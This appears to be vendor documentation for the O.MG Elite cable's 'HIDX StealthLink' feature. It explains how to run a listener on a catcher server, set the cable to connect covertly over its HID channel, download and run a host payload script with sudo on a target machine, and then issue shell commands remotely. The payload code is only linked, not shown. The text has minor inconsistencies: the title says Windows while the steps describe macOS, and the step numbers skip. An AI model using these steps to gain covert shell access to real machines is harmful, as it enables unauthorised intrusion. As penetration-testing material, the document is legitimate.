# HIDX StealthLink - Windows Python Interactive Shell

- [HIDX StealthLink - Windows Python Interactive Shell](#hidx-stealthlink---windows-python-interactive-shell)
  - [1. Getting Started](#1-getting-started)
  - [2. Deploy the Universal Python Listener the follow these steps:](#2-deploy-the-universal-python-listener-the-follow-these-steps)
  - [3. Configuring the O.MG Device](#3-configuring-the-omg-device)
  - [4. Setting up the payload](#4-setting-up-the-payload)
  - [5. Preparing the Host](#5-preparing-the-host)
  - [8. Connecting to the shell](#8-connecting-to-the-shell)


## 1. Getting Started
 - You will need an O.MG Elite Device running the latest v3 firmware.
 - This example will require a Linux system for the catcher host. Please see `Step 2`
 - This tutorial assumes that the O.MG Elite Device will be configured in `Station` mode, [instructions can be found here](https://github.com/O-MG/O.MG-Firmware/wiki#flash-the-omg-device). 
 - A wireless router that can talk to the WiFi Interface of the O.MG Device

![Device Connection Flow](https://i.imgur.com/ahTZIH9.png)

## 2. Deploy the Universal Python Listener on the Catcher Server the follow these steps:
 - We will be using a Linux system to act as the Catcher Host. In this guide we will be using `Ubuntu 22.04` for this guide. 
   - Installing or setting up a Linux system is not covered here. 
 - Make sure the desired port can be used. _You may need to adapt your firewall settings_
    For example if we use TCP Port 1234, you run the following `iptables` command:
    ```bash
    sudo iptables -I INPUT -m tcp -p tcp --dport 1234 -j ACCEPT
    ```
 - Ensure Python3 and screeen is installed by doing:
   ```bash
   sudo apt update
   sudo apt install -y python3 python3-pip screen
   ```
 - Confirm Python3 is installed and version is **greater or equal to 3.8**:
   ```bash
   $python3 --version
   Python 3.11.4
   ```
 - Download the Universal Python Client Listenenamed `stealthlink-client-universal.py` from the [O.MG Firmware Repo HIDX Folder](https://github.com/O-MG/O.MG-Firmware/tree/beta/tools/HIDX/python).
   - Note: To Download directly to your server click `Raw` you will directed to the raw github content page: `https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py`. Copy this URL
   - On the Linux system you will be using type the following
     ```bash
     wget https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-client-universal.py
     ```
 - Once you've downloaded the Universal Client, it is time to launch it. Start by opening screen by typing the command:
   ```bash
   screen
   ```
 - Once screen is launched it will open a new shell type the following:
   ```bash
   python3 stealthlink-client-universal.py 0.0.0.0 1234
   ```
   Note: This instructs the client to listen on all addresses on port TCP 1234
   
 - If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
   ```
   Server Listening on 0.0.0.0:1234
   ```
   Once a client connects you should see:
   ```
   Client connected from 1.2.3.4:37481
   ```
 - To disconnect from screen do the following key combination: `Ctrl+A+D`. (note: To reattach type `screen -x`)
 
### Information Gathered:

Make sure to copy the IP address of the catcher system! 

## 3. Configuring the O.MG Device
- Browse the web administration page and navigate to the ⛭Settings menu and select `USB` tab
- Take note of the VID and PID values you assigned to your device, as you will need them in a moment. 
_Note: Default is Vendor ID is `D3C0` and Product ID is `D34D`_
-  Scroll down to the HIDX Settings section and configure the desired IP and Port. Use the  IP of the device macOS system created above.
_Note: You must use a valid IPv4 address and TCP Port which the O.MG device can connect to_
- Click the "Change Settings" button
- Toggle on `HIDX TCP`
- Toggle on `HIDX AutoStart at Boot`
 
**Your cable is configured for "HIDX Stealth Link: Covert Proxy" usage...**

### Information Gathered: 

Ensure you copy the VENDOR and PRODUCT IDs! 

### Visual Example of Configuration:

![OMG Settings HIDX Options](https://i.imgur.com/mv6c8g0.png)


## 4. Setting up the payload

There are multiple ways to deploy or deliver the payload to the target host, described here is taking the script and converting it to DuckyScript3-Style Syntax. . Our proof of concept, written in Python, can be downloaded here [`stealthlink-host-universal.py PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/stealthlink-host-universal.py). We will be running it directly.




## 5. Preparing the Host

For this tutorial we'll be presuming macOS 12 or greater and that [homebrew](https://brew.sh/) is installed.

- Install python3 by running
  ```brew install python3
  ```
- Create a Virtual Environment
  ```bash
  mkdir ~/payload
  python3 -m venv ~/payload/.venv
  source ~/payload/.venv/bin/activate
  ```
- Download the script:
  ```bash
  wget https://raw.githubusercontent.com/O-MG/O.MG-Firmware/beta/tools/HIDX/python/stealthlink-host-universal.py 
  ```
- Finally, run the python tool:
  ```
  sudo python3 stealthlink-host-universal.py
  ```

## 8. Connecting to the shell

- Once the payload has been exceuted on the target host, go back to the listener host as describe in step 2.
- If successful, the listener should be running and you are able to interact with clients once they connect. You should see the following message if successfully launched
  ```
  Server Listening on 0.0.0.0:1234
  ```
  Once a client connects you should see:
  ```
  Client connected from 1.2.3.4:37481
  ```
- You now may run `sh` commands on the host
- For example some commands you can run:
  ```
  ip addr
  whoami
  ls
  ```
